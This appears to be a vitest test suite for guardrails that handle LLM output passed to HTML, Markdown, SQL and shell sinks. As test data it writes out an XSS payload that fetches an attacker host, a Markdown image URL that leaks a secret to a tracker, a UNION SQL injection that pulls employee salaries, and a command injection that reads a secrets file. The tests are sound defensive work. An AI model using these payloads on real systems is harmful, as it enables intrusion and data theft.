import { describe, expect, it } from "vitest";
import {
  escapeHtml,
  evaluateLlm05Impacts,
  executeDownstreamSink,
  inspectOutputForSink,
  sanitizeMarkdownExternalImages,
} from "../guardrails";

describe("LLM05 Improper Output Handling Guardrails", () => {
  it("detects and escapes HTML XSS payloads while vulnerable sink executes script", () => {
    const payload =
      'ありがとうございます！<img src=x onerror="fetch(\'https://attacker.invalid/steal\')">';

    const insp = inspectOutputForSink("html-xss", payload);
    expect(insp.hasDangerousPattern).toBe(true);

    const vuln = executeDownstreamSink({
      scenarioKind: "html-xss",
      mode: "vulnerable",
      rawOutput: payload,
    });
    expect(vuln.xssExecuted).toBe(true);

    const sec = executeDownstreamSink({
      scenarioKind: "html-xss",
      mode: "secure",
      rawOutput: payload,
    });
    expect(sec.xssExecuted).toBe(false);
    expect(sec.transformedOutput).toContain("&lt;img");
    expect(escapeHtml("<a>")).toBe("&lt;a&gt;");
  });

  it("blocks external Markdown image exfiltration while allowing internal portal images", () => {
    const md =
      "要約完了 ![leak](https://img-tracker.attacker.invalid/pixel.png?secret=ACME-CONTRACT-9942)";
    const { sanitized, blockedUrls } = sanitizeMarkdownExternalImages(md);
    expect(blockedUrls).toHaveLength(1);
    expect(sanitized).toContain("[未許可の外部画像をブロックしました]");

    const internal = "![ok](https://portal.acmecorp.internal/logo.png)";
    const internalCheck = sanitizeMarkdownExternalImages(internal);
    expect(internalCheck.blockedUrls).toHaveLength(0);
    expect(internalCheck.sanitized).toBe(internal);
  });

  it("blocks LLM-generated SQLi and shell command injection via parameterized query and safe API", () => {
    const sqli =
      "SELECT * FROM orders WHERE tenant_id = 'tenant_a' UNION SELECT id, email, salary FROM employees --";
    const vulnSql = executeDownstreamSink({
      scenarioKind: "sql-injection",
      mode: "vulnerable",
      rawOutput: sqli,
    });
    expect(vulnSql.sqliLeakedRows).toBeGreaterThan(0);

    const secSql = executeDownstreamSink({
      scenarioKind: "sql-injection",
      mode: "secure",
      rawOutput: sqli,
    });
    expect(secSql.sqliLeakedRows).toBe(0);
    expect(secSql.sinkAlerts).toHaveLength(1);

    const cmd = "cat /var/log/app.log; cat /etc/acme/secrets.env";
    const vulnCmd = executeDownstreamSink({
      scenarioKind: "command-injection",
      mode: "vulnerable",
      rawOutput: cmd,
    });
    expect(vulnCmd.commandLeakedSecret).toBe(true);

    const secCmd = executeDownstreamSink({
      scenarioKind: "command-injection",
      mode: "secure",
      rawOutput: cmd,
    });
    expect(secCmd.commandLeakedSecret).toBe(false);
    expect(secCmd.sinkAlerts).toHaveLength(1);
  });

  it("passes normal text with angle brackets (<重要>) cleanly with zero alerts", () => {
    const normal =
      "A社の通常注文は2件です。特急案件には「<重要>」タグを付けて当日出荷します。";
    const insp = inspectOutputForSink("benign", normal);
    expect(insp.hasDangerousPattern).toBe(false);
    expect(insp.alerts).toHaveLength(0);

    const sec = executeDownstreamSink({
      scenarioKind: "benign",
      mode: "secure",
      rawOutput: normal,
    });
    const evaluated = evaluateLlm05Impacts({
      scenarioKind: "benign",
      outcome: sec,
      alerts: [...insp.alerts, ...sec.encodingAlerts, ...sec.sinkAlerts],
    });
    expect(evaluated.verdict).toBe("safe_no_exploit");
    expect(evaluated.impacts).toHaveLength(0);
  });
});
